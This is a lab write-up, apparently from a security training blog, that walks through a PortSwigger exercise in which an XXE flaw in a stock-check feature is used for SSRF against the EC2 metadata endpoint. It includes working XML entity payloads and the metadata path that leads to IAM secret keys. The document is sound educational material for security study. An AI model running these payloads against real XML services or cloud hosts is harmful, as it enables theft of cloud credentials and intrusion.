---
title: "XXE: Turn XML External Entities into SSRF (EC2 Metadata)"
date: 2026-02-06 09:24:00 +0700
categories: [BSCP, XXE]
tags: [portswigger, web-security-academy, lab, xxe, ssrf, aws, ec2-metadata]
toc: true
---

**Source:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/xxe)  
**Level:** Apprentice  
**Status:** Not solved

---

## Summary

| Field | Value |
|-------|-------|
| **Vulnerability** | XXE (XML External Entity) in the Check stock feature |
| **Attack chain** | XXE → SSRF → EC2 metadata |
| **Target** | `http://169.254.169.254/` (EC2 metadata endpoint) |
| **Objective** | Obtain the server's IAM secret access key from metadata |

The Check stock feature parses XML input and returns unexpected values in the response. The lab runs a simulated EC2 metadata endpoint at `http://169.254.169.254/`. Exploit XXE to perform SSRF and retrieve the secret access key from the IAM credentials.

---

## How it works

### XXE (XML External Entity)

XML allows defining **external entities** that fetch remote content:

```xml
<!ENTITY xxe SYSTEM "http://example.com/">
```

When the parser encounters `&xxe;`, it:

1. Fetches the URL (`http://example.com/`)
2. Replaces `&xxe;` with the response content

Because the fetch happens **server-side**, this is SSRF: the server makes requests on behalf of the attacker.

### EC2 metadata endpoint

On EC2 instances, metadata is exposed at a special link-local address:

```
http://169.254.169.254/
```

This IP is only reachable from **inside** the instance. Since the XXE fetch runs on the server (the EC2 instance), it can access this endpoint.

Typical metadata path to IAM credentials:

```
/
├── latest/
│   └── meta-data/
│       └── iam/
│           └── security-credentials/
│               └── admin   ← Returns JSON with AccessKeyId, SecretAccessKey, etc.
```

---

## Solution Walkthrough

### Step 1: Intercept the Check stock request

1. Visit a product page and click **Check stock**.
2. Intercept the resulting POST request in Burp Suite.
3. The body is XML (e.g. `stockCheck` with `productId` and `storeId`).

### Step 2: Inject XXE to fetch metadata root

Insert an external entity definition between the XML declaration and the `stockCheck` element:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

Replace the `productId` value with `&xxe;`. Send the request.

The response should contain `Invalid product ID:` followed by the metadata root content (folder names like `latest`).

### Step 3: Iteratively explore the metadata API

Update the URL in the DTD to navigate deeper:

| Step | URL in DTD | Result |
|------|------------|--------|
| 1 | `http://169.254.169.254/` | Folder names |
| 2 | `http://169.254.169.254/latest/` | Next level |
| 3 | `http://169.254.169.254/latest/meta-data/` | meta-data folder |
| 4 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | IAM roles |
| 5 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin` | JSON with credentials |

### Step 4: Extract the SecretAccessKey

The final URL returns JSON similar to:

```json
{
  "Code": "Success",
  "AccessKeyId": "...",
  "SecretAccessKey": "...",
  "Token": "..."
}
```

Copy the `SecretAccessKey` value and submit it to solve the lab.

---

## Attack flow diagram

```
[Attacker] ── XML with &xxe; ──► [Web Server]
                                    │
                                    │ Parse XXE
                                    │ Fetch http://169.254.169.254/...
                                    ▼
                             [Metadata API]
                                    │
                                    │ Returns JSON with SecretAccessKey
                                    ▼
[Attacker] ◄── Response with metadata ── [Web Server]
```

---

## Key Concepts

### XXE → SSRF

XXE with `SYSTEM "http://..."` causes the XML parser to perform HTTP requests from the server. This is SSRF: the attacker induces the server to request internal or external URLs.

### EC2 metadata

The metadata service at `169.254.169.254` is used by the instance to obtain IAM role credentials, instance IDs, etc. If an attacker can SSRF to this endpoint, they may obtain credentials with significant privileges.

### Why it matters

- XXE is common when XML parsers allow external entities by default.
- EC2 instances with IAM roles expose credentials via metadata.
- Cloud environments often have sensitive internal endpoints; SSRF can reach them.

---

## Payload reference

| Purpose | Payload |
|---------|---------|
| Fetch metadata root | `<!ENTITY xxe SYSTEM "http://169.254.169.254/">` |
| IAM credentials | `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">` |

---

## References

- [XXE injection](https://portswigger.net/web-security/xxe)
- [Exploiting XXE to perform SSRF attacks (lab)](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf)
